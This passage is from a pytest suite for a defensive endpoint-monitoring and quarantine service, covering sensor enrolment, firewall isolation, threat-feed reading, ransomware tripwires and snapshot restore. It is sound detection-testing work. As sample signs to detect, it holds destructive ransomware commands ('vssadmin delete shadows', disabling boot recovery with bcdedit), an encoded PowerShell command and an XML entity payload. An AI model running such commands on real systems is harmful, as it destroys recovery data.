    B.restart(b, 5000.0)
    assert b["first"] == 5000.0 and not b["graduated"]                                           # the watcher was just installed: a new learning time


def test_only_what_was_not_flagged_is_learned_and_nothing_from_a_report_with_a_strong_sign():
    b = B.fresh(0)
    r = rep(conns=[{"proc": "acct.exe", "dst": "203.0.113.5", "port": 443}, {"proc": "bad.exe", "dst": "203.0.113.99", "port": 4444}],
            persist=[{"kind": "task", "name": "Good", "path": "C:\\Program Files\\Acct\\upd.exe"}, {"kind": "task", "name": "Odd", "path": "C:\\Users\\a\\AppData\\Local\\Temp\\x.exe"}])
    for _ in range(2):
        B.absorb(b, r, [F("bad-port", 48)], flagged_conns={("bad.exe", "203.0.113.99", 4444)}, flagged_persist={"task|odd"})
    seen = B.seen_dest(b)
    assert seen("acct.exe", "203.0.113.5", 443) and not seen("bad.exe", "203.0.113.99", 4444)
    assert b["persist"] == ["task|good"]
    b2 = B.fresh(0)
    B.absorb(b2, r, [F("office-shell", 78, strong=True)])
    assert b2["dest"] == {} and b2["persist"] == []
    B.seed(b2, r)
    assert set(b2["persist"]) == {"task|good", "task|odd"}                                       # the first report: what starts by itself today is what the machine always had


def test_the_catalog_is_complete():
    assert len(K.SOURCES) == 10 and sorted(s["n"] for s in K.SOURCES) == list(range(1, 11))
    for s in K.SOURCES:
        for u in s["urls"]:
            assert u.startswith("https://") and u.split("/")[2] in K.SOURCE_HOSTS, u
    ids = {f["id"] for f in K.FEATURES}
    assert GUARDS | BEHAVIOURS == ids and {"pattern_guard", "continuity_brake"} <= ids
    assert all(f["what"] and f["does"] for f in K.FEATURES)
    assert all(g in ids for t in K.THEMES for g in t["guards"])
    assert not set(R.RENTABLE) & set(R.VENDOR_SUFFIXES)                                          # a place anybody can rent is never "the maker's own"


# ---- the firewall: its quarantine table and its connection table ------------------------------------------------------------------------------------------------
def test_quarantined_machines_are_cut_off_from_everything_including_their_own_zone():
    p = {"port": 8443, "isolated": ["10.20.0.5"], "isolated_macs": ["52:54:00:12:34:56"]}
    t = SC.ruleset(p)
    assert "ip saddr @isolated4" in t and "ip daddr @isolated4" in t and "quarantined-in" in t and "quarantined-out" in t
    assert "table bridge vmos_isolate" in t and "ether saddr @isomac" in t and "52:54:00:12:34:56" in t
    assert t.index("quarantined-in") < t.index("secluded-may-report")                   # nothing is let through before the quarantine drop
    assert SC.ruleset({"port": 8443}) == SC.remove_text() and "bridge vmos_isolate" in SC.remove_text()
    with pytest.raises(Exception):
        SC.check({"port": 8443, "isolated": ["not-an-ip"]})
    with pytest.raises(Exception):
        SC.check({"port": 8443, "isolated_macs": ["zz"]})


CT = """tcp      6 431979 ESTABLISHED src=10.77.0.11 dst=140.82.112.26 sport=51522 dport=443 packets=12 bytes=3400 src=140.82.112.26 dst=203.0.113.9 sport=443 dport=51522 packets=10 bytes=9000 [ASSURED] mark=0 use=1
udp      17 29 src=10.77.0.11 dst=8.8.8.8 sport=5353 dport=53 [UNREPLIED] src=8.8.8.8 dst=203.0.113.9 sport=53 dport=5353 mark=0 use=1
icmp     1 29 src=10.77.0.12 dst=8.8.8.8 type=8 code=0 id=1234 src=8.8.8.8 dst=203.0.113.9 type=0 code=0 id=1234 mark=0 use=1
tcp      6 100 SYN_SENT src=198.51.100.7 dst=203.0.113.9 sport=4000 dport=443 [UNREPLIED] src=10.77.0.12 dst=198.51.100.7 sport=443 dport=4000 mark=0 use=1
not a line
"""


def test_the_connection_table_is_read_as_each_connection_was_opened_not_as_it_is_answered():
    c = parse_conntrack(CT)
    assert len(c) == 4
    assert (c[0]["src"], c[0]["dst"], c[0]["sport"], c[0]["dport"], c[0]["bytes_out"], c[0]["bytes_in"], c[0]["state"]) == ("10.77.0.11", "140.82.112.26", "51522", "443", 3400, 9000, "ESTABLISHED")
    assert c[1]["proto"] == "udp" and c[1]["bytes_out"] is None and not c[1]["replied"] and c[1]["state"] == ""
    assert c[2]["sport"] == "" and c[3]["reply_src"] == "10.77.0.12"


def test_the_connections_list_names_the_machine_that_opened_each_connection(site, monkeypatch):
    app, op, core, g = site
    a = core.create_vm("Front desk", 0.01, 64, 1)["id"]
    b = core.create_vm("Web server", 0.01, 64, 1)["id"]
    ipa, ipb = core.fw.ensure(a)["ip"], core.fw.ensure(b)["ip"]
    monkeypatch.setattr(type(core.fw), "live", property(lambda s: True))
    monkeypatch.setattr("shutil.which", lambda x: "/usr/sbin/" + x)
    text = CT.replace("10.77.0.11", ipa).replace("10.77.0.12", ipb)
    core.fw.run = lambda argv, **k: type("R", (), {"stdout": text, "returncode": 0})()
    rows = core.fw.connections()
    web = next(r for r in rows if r["dport"] == "443" and r["src"] == ipa)
    assert web["src_name"] == "Front desk" and web["dst"] == "140.82.112.26"                    # it used to show the answer's path: the far end as "from", this server's own address as "to"
    pub = next(r for r in rows if r["src"] == "198.51.100.7")
    assert pub["dst"] == ipb and pub["dst_name"] == "Web server"                                # a published service: the visitor is passed on to the machine
    assert [c["dst"] for c in core.smart.flows() if c["src"] == ipa] == ["140.82.112.26", "8.8.8.8"]


# ---- Horizon Watch ----------------------------------------------------------------------------------------------------------------------------------------------
def test_horizon_watch_reads_all_ten_sources_keeps_indicators_and_writes_the_brief():
    box = {}
    i = I.Intel(lambda: box.get("s"), lambda s: box.__setitem__("s", json.loads(json.dumps(s))), demo.get, time.time)
    out = i.refresh(force=True)
    assert len(out["read"]) == 10 and out["failed"] == []
    ips, _ = i.iocs()
    assert "198.51.100.23" in ips and "Feodo" in ips["198.51.100.23"]
    b = i.brief({"egress_guard"})
    assert b["sources_ok"] == 10 and b["themes"] and {t["id"] for t in b["themes"]} >= {"ai_malware", "ransomware"}
    ai = next(t for t in b["themes"] if t["id"] == "ai_malware")
    assert ai["gap"] and "ai_guard" in ai["gap"] and any(g["id"] == "ai_guard" for g in ai["guards"])
    assert any("AI Threat Guard" in x for x in b["to_do"])


def test_a_source_that_is_down_is_shown_as_down_and_the_rest_carry_on():
    def get(url, **k):
        if "krebs" in url:
            raise OSError("down")
        return demo.get(url)
    i = I.Intel(lambda: None, lambda s: None, get, time.time)
    out = i.refresh(force=True)
    assert out["failed"] == ["krebs"] and len(out["read"]) == 9
    assert next(s for s in i.status() if s["id"] == "krebs")["ok"] is False


def test_the_reader_only_fetches_listed_https_hosts_and_refuses_unsafe_xml():
    with pytest.raises(Exception):
        I.http_get("http://www.cisa.gov/x")
    with pytest.raises(Exception):
        I.http_get("https://evil.example/feed")
    with pytest.raises(ValueError):
        I.parse_rss('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "boom">]><rss><channel><item><title>&x;</title></item></channel></rss>')


@pytest.mark.parametrize("new,on", [(4, False), (9, True)])
def test_heightened_watch_needs_a_real_burst_of_exploited_weaknesses(new, on):
    def get(url, **k):
        if "known_exploited" in url:
            return json.dumps({"catalogVersion": "x", "vulnerabilities": [{"cveID": f"CVE-1-{n}", "dateAdded": time.strftime("%Y-%m-%d"), "vendorProject": "v", "product": "p", "vulnerabilityName": "n"} for n in range(new)]})
        if "infocon" in url:
            return json.dumps({"status": "green"})
        return demo.get(url)
    i = I.Intel(lambda: None, lambda s: None, get, time.time)
    i.refresh(force=True)
    assert i.heightened()["on"] is on                                                           # a handful are added in any ordinary week


# ---- the service, with real machines ---------------------------------------------------------------------------------------------------------------------------------
LAB_DNS: dict[str, list] = {}          # what the server's own name look-ups answer in these tests: {name: [addresses]}. A name that is not here does not exist


@pytest.fixture
def lab(site):
    app, op, core, g = site
    sm = core.smart
    assert sm is not None and not sm.demo and sm.resolve is None      # (the tests' server looks nothing up on the Internet by itself)
    LAB_DNS.clear()
    sm.resolve = lambda name: LAB_DNS.get(name, [])
    sm.sync_mail = True                                         # mail is sent from a thread of its own; here it is sent at once so that a test can look at it
    a = core.create_vm("Front desk", 0.01, 64, 1)["id"]
    b = core.create_vm("Accounts", 0.01, 64, 1)["id"]
    for v in (a, b):
        core.fw.ensure(v)
    sm.set_cfg(ADM, {"learn_hours": 0})
    sm.intel.refresh = lambda *a, **k: {}                       # nothing in these tests reaches for the Internet
    return app, op, core, sm, a, b


def enrol(sm, core, vid):
    ip = core.fw.ensure(vid)["ip"]
    sm.hits.clear()
    c = sm.new_code(ADM, vid, "https://192.168.1.10:8443")
    r = sm.agent_enrol(c["code"], ip)
    return f"{r['id']}.{r['secret']}", ip


def report(sm, tok, ip, **kw):
    sm._limit = lambda *a, **k: True
    return sm.report(tok, ip, kw)


# A document that starts PowerShell: one strong sign, the classic first step of an attack.
WORD = dict(procs=[{"name": "powershell.exe", "path": PS, "parent": "WINWORD.EXE", "cmd": "powershell -nop", "signed": True}])
ODD = dict(conns=[{"proc": "winlogon.exe", "dst": "203.0.113.50", "port": 443}])                # a program with no business on the Internet at all
WEAK = dict(cmds=[{"proc": "powershell.exe", "cmd": "powershell -enc " + "QQBB" * 15}])         # a hidden, encoded command: worth a look, nothing more


def test_sensor_enrolment_needs_the_machines_own_address_a_valid_code_and_the_code_works_once(lab):
    _, _, core, sm, a, b = lab
    ip = core.fw.ensure(a)["ip"]
    c = sm.new_code(ADM, a, "https://192.168.1.10:8443")
    with pytest.raises(SmartError):
        sm.agent_enrol(c["code"], core.fw.ensure(b)["ip"])                  # another machine's address
    sm.hits.clear()
    r = sm.agent_enrol(c["code"], ip)
    sm.hits.clear()
    with pytest.raises(SmartError):
        sm.agent_enrol(c["code"], ip)                                        # used
    tok = f"{r['id']}.{r['secret']}"
    assert report(sm, tok, ip, procs=[])["ok"]
    with pytest.raises(SmartError) as e:
        report(sm, tok, core.fw.ensure(b)["ip"])                             # a report from the wrong machine is not believed
    assert e.value.status == 403
    with pytest.raises(SmartError) as e:
        report(sm, a + ".wrong", ip)
    assert e.value.status == 401
    with pytest.raises(Exception):
        sm.new_code("wrong password", a, "https://192.168.1.10:8443")


def test_a_strong_sign_quarantines_the_machine_cuts_it_off_and_pops_up_a_warning(lab, monkeypatch):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    mac = core.fw.ensure(a)["mac"]
    sent, saves = [], []
    monkeypatch.setattr(core.mail, "send", lambda to, subj, text, **k: sent.append((to, subj, text)))
    sm.set_cfg(ADM, {"notify_email": "it@example.com"})
    real = core.index.save
    monkeypatch.setattr(core.index, "save", lambda: (saves.append(1), real())[1])
    report(sm, tok, ip, **WORD)
    assert sm.status_of(a) == "quarantined" and sm.is_quarantined(a)
    assert saves                                                             # written to disk at once: a restart must not let it out
    plan = sm.firewall_plan()
    assert plan["isolated"] == [ip] and plan["isolated_macs"] == [mac.lower()]
    assert core.fw._secluded_plan(core.fw.policy(), core.fw.machines(core.fw.policy(), heal=False))["isolated"] == [ip]          # the firewall's own plan carries it
    al = sm.alert()
    assert al["total"] == 1 and al["flags"][0]["state"] == "critical" and al["flags"][0]["isolated"] and "powershell.exe" in al["flags"][0]["reasons"][0]["text"]
    assert al["flags"][0]["recommended"]
    assert sent and "quarantined" in sent[0][1] and "powershell.exe" in sent[0][2] and sent[0][0] == "it@example.com"
    sm.ack(al["flags"][0]["id"])
    assert sm.alert()["total"] == 0
    assert Smart(core).firewall_plan()["isolated"] == [ip]                    # and after a restart it is still cut off


def test_a_quarantined_machine_that_was_moved_is_cut_off_at_the_address_it_has_now(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    report(sm, tok, ip, **WORD)
    ms = [dict(m, ip="10.99.0.7") if m["vid"] == a else m for m in core.fw.machines(core.fw.policy(), heal=False)]
    assert sm.firewall_plan(ms)["isolated"] == ["10.99.0.7"]


def test_while_a_machine_is_learning_a_strong_sign_warns_and_small_oddities_become_its_normal(lab):
    _, _, core, sm, a, b = lab
    w = World(sm, core, learn_hours=48)
    tok, ip = enrol(sm, core, a)
    odd = [{"name": "acct.exe", "path": "C:\\Users\\a\\AppData\\Local\\Acct\\acct.exe", "parent": "explorer.exe"}]       # an unsigned business program in a user folder: a small oddity
    for _ in range(3):
        report(sm, tok, ip, procs=odd)
        w.clock.t += 300
    assert sm.status_of(a) == "ok" and not sm.flags()                                       # counted, not shown
    report(sm, tok, ip, procs=odd, **ODD)
    assert sm.status_of(a) == "critical" and not sm.is_quarantined(a)                       # a strong sign: told, not cut off
    assert "learning" in sm.flags()[0]["why"]
    w.clock.t += 49 * 3600                                                                  # the learning time is over
    report(sm, tok, ip, procs=odd, **ODD)
    assert not sm.is_quarantined(a) and "waits for your decision" in sm.flags()[0]["why"]   # what it already did then never cuts it off by surprise now
    assert all(r["rule"] != "userland-exec" for r in sm.flags()[0]["reasons"])              # and the small oddity is simply its normal
    assert next(m for m in sm.machines() if m["vid"] == a)["held"] == 1
    report(sm, tok, ip, procs=odd + WORD["procs"], **ODD)
    assert sm.is_quarantined(a)                                                             # something NEW does


def test_a_fatal_sign_quarantines_even_while_learning(lab):
    _, _, core, sm, a, b = lab
    sm.set_cfg(ADM, {"learn_hours": 48})
    tok, ip = enrol(sm, core, a)
    report(sm, tok, ip, cmds=[{"cmd": "vssadmin delete shadows /all /quiet", "proc": "cmd.exe"}])
    assert not sm.is_quarantined(a) and sm.status_of(a) == "critical"                           # one such command, while learning: a serious alert, and a person decides (a clean-up script does this too)
    tok2, ip2 = enrol(sm, core, b)
    report(sm, tok2, ip2, cmds=[{"cmd": "vssadmin delete shadows /all /quiet", "proc": "cmd.exe"}, {"cmd": "bcdedit /set {default} recoveryenabled no", "proc": "cmd.exe"}])
    assert sm.is_quarantined(b)                                                                  # restore points deleted and recovery switched off together: only ransomware does that
    sm._limit = lambda *a, **k: True
    report(sm, tok, ip, decoys=[{"name": "Passwords - backup.txt", "what": "changed"}])
    assert sm.is_quarantined(a)                                                                  # and a decoy that was rewritten


def test_one_weak_sign_warns_but_does_not_cut_off_and_old_alerts_close_by_themselves(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    report(sm, tok, ip, **WEAK)
    assert sm.status_of(a) == "suspicious" and not sm.is_quarantined(a)
    sm.now = lambda: time.time() + 7 * 3600
    sm.tick()
    assert sm.flags()[0]["closed"] and sm.status_of(a) == "ok"


def test_a_serious_alert_does_not_close_by_itself_until_the_administrator_has_seen_it(lab):
    _, _, core, sm, a, b = lab
    sm.set_cfg(ADM, {"features": {"quarantine": False}})
    tok, ip = enrol(sm, core, a)
    report(sm, tok, ip, **WORD)
    f = sm.flags()[0]
    assert f["state"] == "critical" and not f["isolated"]
    sm.now = lambda: time.time() + 7 * 3600
    sm.tick()
    assert not sm.flags()[0]["closed"]
    sm.ack(f["id"])
    sm.now = lambda: time.time() + 14 * 3600
    sm.tick()
    assert sm.flags()[0]["closed"]


def test_this_is_normal_for_us_is_remembered_for_that_machine_and_needs_the_admin_password(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    body = dict(procs=[{"name": "acct.exe", "path": "C:\\Users\\a\\AppData\\Local\\Acct\\acct.exe", "parent": "explorer.exe"}], conns=[{"proc": "acct.exe", "path": "C:\\Users\\a\\AppData\\Local\\Acct\\acct.exe", "dst": "192.0.2.77", "port": 8080}])
    report(sm, tok, ip, **body)
    f = sm.flags()[0]
    assert f["state"] == "suspicious"
    with pytest.raises(Exception):
        sm.dismiss("wrong", f["id"], learn=True)
    sm.dismiss(ADM, f["id"], learn=True)
    report(sm, tok, ip, **body)
    assert sm.status_of(a) == "ok" and not [x for x in sm.flags() if not x["closed"]]
    tok_b, ip_b = enrol(sm, core, b)
    report(sm, tok_b, ip_b, **body)
    assert sm.status_of(b) == "suspicious"                                                 # taught for one machine only


def test_a_machine_let_back_out_is_not_cut_off_again_for_the_same_thing_five_minutes_later(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    report(sm, tok, ip, **WORD)
    with pytest.raises(Exception):
        sm.release("wrong", a)
    assert sm.is_quarantined(a)
    sm.release(ADM, a)
    assert not sm.is_quarantined(a) and sm.firewall_plan()["isolated"] == [] and sm.status_of(a) == "ok"
    report(sm, tok, ip, **WORD)
    assert not sm.is_quarantined(a) and sm.status_of(a) == "critical"                       # the same sign: a serious warning again, but the administrator already decided
    report(sm, tok, ip, **WORD, **ODD)
    assert sm.is_quarantined(a)                                                             # a new one cuts it off
    sm.release(ADM, a, learn=True)
    report(sm, tok, ip, **WORD, **ODD)
    assert sm.status_of(a) == "ok"                                                          # "this was fine: do not flag it again"


def test_herd_immunity_warns_the_other_machines_and_cuts_one_off_only_with_a_sign_of_its_own(lab):
    _, _, core, sm, a, b = lab
    c = core.create_vm("Third", 0.01, 64, 1)["id"]
    core.fw.ensure(c)
    tok_a, ip_a = enrol(sm, core, a)
    tok_b, ip_b = enrol(sm, core, b)
    tok_c, ip_c = enrol(sm, core, c)
    chrome = {"proc": "chrome.exe", "path": "C:\\Program Files\\Google\\Chrome\\chrome.exe", "dst": "203.0.113.50", "port": 443, "signed": True}
    report(sm, tok_b, ip_b, conns=[chrome])                                                  # machine B talked to it quietly, through a browser
    assert sm.status_of(b) == "ok"
    report(sm, tok_a, ip_a, **ODD)                                                           # then A is found out
    assert sm.is_quarantined(a)
    fa = next(f for f in sm.flags() if f["vid"] == a)
    assert fa["herd"]["ips"] == ["203.0.113.50"] and [h["name"] for h in fa["herd"]["hits"]] == ["Accounts"]
    assert not sm.is_quarantined(b) and sm.status_of(b) == "suspicious"                      # B is warned about, never cut off for sharing an address with thousands of sites
    assert "Front desk" in next(f for f in sm.flags() if f["vid"] == b)["reasons"][0]["text"]
    assert "203.0.113.50" in sm._j("smart:deny", {})
    # the address stays on the watch list for a week: a third machine that touches it is warned about too...
    report(sm, tok_c, ip_c, conns=[chrome])
    assert sm.status_of(c) == "suspicious" and not sm.is_quarantined(c)
    # ...a weak sign of its own on top is still only a warning...
    report(sm, tok_c, ip_c, conns=[chrome], **WEAK)
    assert not sm.is_quarantined(c) and sm.status_of(c) == "suspicious"
    # ...even Windows Explorer itself talking to that very address does not make the match a reason to cut off (an add-on in Explorer can do that, on many machines at once)...
    LAB_DNS["files-sync-update.top"] = ["203.0.113.50"]
    report(sm, tok_c, ip_c, conns=[chrome, {"proc": "explorer.exe", "path": "C:\\Windows\\explorer.exe", "dst": "203.0.113.50", "port": 443, "host": "files-sync-update.top", "signed": True}])
    assert not sm.is_quarantined(c) and {"never-net", "herd-ip"} <= set(next(f for f in sm.flags() if f["vid"] == c and not f["closed"])["rules"])
    # ...it is cut off, like any machine, by a strong sign of its own
    report(sm, tok_c, ip_c, conns=[chrome] + ODD["conns"])
    assert sm.is_quarantined(c)
    sm.now = lambda: time.time() + 8 * 86400
    assert sm._ioc()[2] == {}                                                               # after a week it is forgotten


def test_the_business_continuity_brake_never_lets_judgement_calls_cut_off_a_large_part_of_the_business(lab):
    _, _, core, sm, a, b = lab
    more = [core.create_vm(f"PC {i}", 0.01, 64, 1)["id"] for i in range(6)]
    sm.set_cfg(ADM, {"features": {"herd_immunity": False}})
    toks = {v: enrol(sm, core, v) for v in [a, b] + more}
    limit = max(2, -(-len(sm._watched()) // 4))
    hit = [a, b] + more
    for v in hit[:limit]:
        report(sm, *toks[v], **WORD)
        assert sm.is_quarantined(v)
    report(sm, *toks[hit[limit]], **WORD)
    held = next(f for f in sm.flags() if f["vid"] == hit[limit])
    assert not sm.is_quarantined(hit[limit]) and held["state"] == "critical" and "Business Continuity Brake" in held["why"]      # a serious warning that waits for a person
    report(sm, *toks[hit[limit + 1]], decoys=[{"name": "Passwords - backup.txt", "what": "changed"}])
    assert sm.is_quarantined(hit[limit + 1])                                                # ransomware at work is never held back
    sm.quarantine(hit[limit], held["id"], manual=True)
    assert sm.is_quarantined(hit[limit])                                                    # the administrator can always cut one off by hand
    sm.set_cfg(ADM, {"features": {"continuity_brake": False}})
    report(sm, *toks[hit[limit + 2]], **WORD)
    assert sm.is_quarantined(hit[limit + 2])


def test_the_switches_work_a_guard_that_is_off_does_not_speak_and_quarantine_off_only_warns(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    sm.set_cfg(ADM, {"features": {"quarantine": False}})
    report(sm, tok, ip, **ODD)
    assert sm.status_of(a) == "critical" and not sm.is_quarantined(a)
    sm.dismiss(ADM, sm.flags()[0]["id"])
    sm.set_cfg(ADM, {"features": {"egress_guard": False, "quarantine": True}})
    report(sm, tok, ip, **ODD)
    assert sm.status_of(a) == "ok"
    with pytest.raises(SmartError):
        sm.set_cfg(ADM, {"features": {"nope": True}})
    with pytest.raises(SmartError):
        sm.set_cfg(ADM, {"features": {"quiet_swap": "maybe"}})
    with pytest.raises(SmartError):
        sm.set_cfg(ADM, {"sensitivity": "wild"})
    with pytest.raises(Exception):
        sm.set_cfg("wrong", {"sensitivity": "strict"})
    assert sm.set_cfg(ADM, {"learn_hours": 0})["learn_hours"] == 0 and Smart(core).cfg()["learn_hours"] == 0      # nought is a choice, not "not set"


def test_a_maintenance_window_quiets_the_guards_but_not_the_ransomware_tripwire(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    sm.set_cfg(ADM, {"maintenance_hours": 2})
    assert sm.calm()
    report(sm, tok, ip, **WORD)
    assert not sm.is_quarantined(a) and sm.status_of(a) == "critical"
    report(sm, tok, ip, decoys=[{"name": "Passwords - backup.txt", "what": "changed"}])
    assert sm.is_quarantined(a)
    sm.set_cfg(ADM, {"features": {"installer_aware": False}})
    assert not sm.calm()


def test_a_drill_shows_an_alert_without_cutting_anything_off(lab):
    _, _, core, sm, a, b = lab
    r = sm.drill(ADM, a)
    assert r["would_isolate"] and r["findings"] and not sm.is_quarantined(a)
    assert sm.alert()["total"] == 0 and sm.flags()[0]["test"]


def test_quiet_swap_explains_what_it_would_do_and_why_it_cannot(lab):
    _, _, core, sm, a, b = lab
    assert not sm.swap_plan(a, time.time())["possible"] and "restore point" in sm.swap_plan(a, time.time())["why"]
    core.snapshot(a)
    p = sm.swap_plan(a, time.time() + 3600)
    assert p["possible"] and p["strategy"] == "restore" and p["point"]["id"] and "goes back further" in p["text"]
    assert not sm.swap_plan(a, time.time() - 3600)["possible"]                              # that restore point is newer than the trouble


def test_quiet_swap_puts_back_a_clean_machine_keeps_a_sealed_copy_and_goes_back_further_the_next_time(lab, monkeypatch):
    _, _, core, sm, a, b = lab
    st = core._store(a)
    st.write(0, b"CLEAN" * 100)
    st.flush()
    core.snapshot(a)
    time.sleep(1.1)
    st.write(0, b"EVIL!" * 100)
    st.flush()
    tok, ip = enrol(sm, core, a)
    fl_since = time.time() + 1200
    report(sm, tok, ip, **WORD)
    f = sm.flags()[0]
    sm._upd_flag(f["id"], since_clean=fl_since)
    before = len(core.index.vms())
    j = sm.swap(ADM, a, f["id"])
    assert j["state"] == "running"
    end = time.time() + 60
    while time.time() < end and sm._flag_by(f["id"])["swap"]["state"] == "running":
        time.sleep(0.3)
    sw = sm._flag_by(f["id"])["swap"]
    assert sw["state"] == "done", sw
    assert len(core.index.vms()) == before + 1                                              # the evidence copy
    ev = sw["evidence"]
    assert sm.is_quarantined(ev) and not sm.is_quarantined(a)
    assert core._store(a).read(0, 5) == b"CLEAN" and core._store(ev).read(0, 5) == b"EVIL!"
    # the trouble comes back: the restore point that was used did not cure it, so it is not offered again
    p = sm.swap_plan(a, time.time() + 3600)
    assert not p["possible"] and "older than the one already tried" in p["why"]
    report(sm, tok, ip, **WORD)
    assert sm.is_quarantined(a)                                                             # (a clean machine starts with a clean slate: the same sign cuts it off again)
    f2 = next(x for x in sm.flags() if x["vid"] == a and not x["closed"])
    assert sm.swap(None, a, f2["id"], auto=True)["state"] == "impossible"                   # and never twice in a day by itself: a person decides


def test_automatic_quiet_swap_only_runs_when_asked_to(lab, monkeypatch):
    _, _, core, sm, a, b = lab
    calls = []
    monkeypatch.setattr(sm, "swap", lambda *x, **k: calls.append(x))
    tok, ip = enrol(sm, core, a)
    report(sm, tok, ip, **WORD)
    assert calls == []                                                                       # the default is Ask
    sm.release(ADM, a, learn=False)
    sm.set_cfg(ADM, {"features": {"quiet_swap": "auto"}})
    report(sm, tok, ip, **WORD, **ODD)
    assert len(calls) == 1


def test_the_clock_never_fails_and_a_watcher_that_goes_silent_is_a_sign_of_its_own(lab, monkeypatch):
    _, _, core, sm, a, b = lab
    w = World(sm, core)
    w.enrol(a)
    monkeypatch.setattr(core, "is_running", lambda vid: True)
    for _ in range(5):                                                                       # 25 minutes of traffic and not a word from the watcher
        w.send(a, "chrome.exe", "203.0.113.7", 2000, 9000, host="www.example.org")
        w.step(300, report=False)
    assert "pol:watcher-silent" in w.rules(a) and w.state(a) == "suspicious"
    monkeypatch.setattr(sm, "observe_flows", lambda: 1 / 0)
    monkeypatch.setattr(sm, "_republish", lambda: 1 / 0)
    sm.last_flow = 0
    sm.tick()                                                                                # must not raise: the scheduler runs the other services after this one


# ---- the web doors ----------------------------------------------------------------------------------------------------------------------------------------------
def test_the_page_the_popup_and_the_sensor_doors(lab):
    app, op, core, sm, a, b = lab
    from test_portal_api import H
    r = op.get("/api/smart").json()
    assert len(r["features"]) == len(K.FEATURES) == 15 and len(r["sources"]) == 10 and r["sensitivity"] == "balanced" and r["counts"]["watched"] >= 3
    assert next(f for f in r["features"] if f["id"] == "quiet_swap")["value"] == "ask"
    assert op.post("/api/smart/settings", json={"admin_password": "nope", "sensitivity": "strict"}, headers=H).status_code in (400, 401, 403)
    assert op.post("/api/smart/settings", json={"admin_password": ADM, "sensitivity": "strict"}, headers=H).json()["sensitivity"] == "strict"
    op.post("/api/smart/settings", json={"admin_password": ADM, "sensitivity": "balanced"}, headers=H)
    assert op.get("/api/smart/alert").json()["total"] == 0
    pic = op.get(f"/api/smart/machine/{a}/picture").json()
    assert pic["name"] == "Front desk" and pic["rows"] == []
    assert op.get("/api/smart/machine/nope/picture").status_code == 404
    # the doors a machine uses need no sign-in but prove themselves
    sm._watched_real = sm._watched
    sm._watched = lambda: [dict(w, ip="testclient") for w in sm._watched_real()]
    c = op.post(f"/api/smart/machine/{a}/code", json={"admin_password": ADM, "kind": "windows", "host": "192.168.1.10"}, headers=H).json()
    assert c["code"] and c["commands"]["steps"]
    from fastapi.testclient import TestClient
    anon = TestClient(app)
    script = anon.get(f"/smart/sensor/windows/{c['code']}")
    assert script.status_code == 200 and c["code"] in script.text and "SmartSecurity" in script.text
    assert anon.get("/smart/sensor/windows/AAAA-AAAA-AAAA-AAAA").status_code == 403
    assert anon.post("/smart/report", json={}, headers=H).status_code == 401
    sm.hits.clear()
    en = anon.post("/smart/enrol", json={"code": c["code"]}, headers=H).json()
    assert en["id"] == a and en["secret"]
    assert anon.post("/smart/enrol", json={"code": c["code"]}, headers=H).status_code == 429              # tries are spaced out
    sm.hits.clear()
    assert anon.post("/smart/enrol", json={"code": c["code"]}, headers=H).status_code == 403              # once
    ok = anon.post("/smart/report", json=WORD, headers={**H, "Authorization": f"Bearer {en['id']}.{en['secret']}"})
    assert ok.status_code == 200
    assert op.get("/api/smart/alert").json()["total"] == 1
    assert anon.get("/api/smart").status_code in (401, 403)                                                    # the page itself needs a sign-in
    assert anon.get(f"/api/smart/machine/{a}/picture").status_code in (401, 403)


def test_a_report_of_any_shape_never_breaks_the_door(lab):
    _, _, core, sm, a, b = lab
    tok, ip = enrol(sm, core, a)
    junk = [{"procs": "x", "conns": [1, None, {"port": "a", "dst": 5}], "socks": [{"l": "x"}, {"l": 99999999}, {"l": True}, 7], "names": [1], "files": 3, "rate": [], "decoys": [{}], "sampled": "many", "boot": "now"},
            {"procs": [{"name": None, "path": 7, "cmd": {"a": 1}}], "persist": [{"kind": 1, "name": None}], "cmds": [{"cmd": None}], "dns": [None, 5, "a" * 500], "names": {"1.2.3.4": 5, "7": "x.y"}}, {}]
    for j in junk:
        assert report(sm, tok, ip, **j)["ok"]
    assert sm.status_of(a) == "ok"


def test_the_open_door_stops_reading_an_oversized_or_nonsense_report(lab):
    app, _, core, sm, a, b = lab
    from fastapi.testclient import TestClient
    from test_portal_api import H
    from vmos.smartapi import MAX_BODY
    anon = TestClient(app)
    sm._watched_real = sm._watched
    sm._watched = lambda: [dict(w, ip="testclient") for w in sm._watched_real()]
    sm.hits.clear()
    c = sm.new_code(ADM, a, "https://192.168.1.10:8443")
    en = anon.post("/smart/enrol", json={"code": c["code"]}, headers=H).json()
    auth = {**H, "Authorization": f"Bearer {en['id']}.{en['secret']}", "Content-Type": "application/json"}
    sm._limit = lambda *a, **k: True
    big = b'{"procs": [' + b'{"name": "a"},' * (MAX_BODY // 14 + 10) + b'{}]}'
    assert len(big) > MAX_BODY
    assert anon.post("/smart/report", content=big, headers=auth).status_code == 413                       # it says how long it is: refused before it is read

    def pieces():                                                                                         # no length given: it comes in pieces, for as long as anyone listens
        for _ in range(400):
            yield b"x" * 65536
    assert anon.post("/smart/report", content=pieces(), headers=auth).status_code == 413
    assert anon.post("/smart/enrol", content=pieces(), headers=H).status_code == 413                      # the door a stranger can knock on, too
    for junk in (b"not json", b"[1, 2]", b'"text"', b"[" * 200_000, b'{"a":' * 50_000):                    # and what is not a report is refused, never an error of the server's
        r = anon.post("/smart/report", content=junk, headers=auth)
        assert r.status_code == 400 and "not a report" in r.json()["error"], (junk[:20], r.status_code)
    assert anon.post("/smart/report", content=b'{"procs": []}', headers={**auth, "Content-Length": "abc"}).status_code in (400, 200)
    assert anon.post("/smart/report", json={"procs": []}, headers=auth).status_code == 200                 # an honest report still goes through
    assert sm.status_of(a) == "ok"


def test_a_stranger_knocking_with_made_up_names_leaves_nothing_behind(lab):
    app, op, core, sm, a, b = lab
    from fastapi.testclient import TestClient
    from test_portal_api import H
    anon = TestClient(app)
    def records():
        return sorted(r["k"] for r in core.index.q("SELECT k FROM kv WHERE k LIKE 'smart:m:%'"))
    sm.machines()                                                                                           # the real machines are known from the first look
    before = records()
    assert f"smart:m:{a}" in before and f"smart:m:{b}" in before
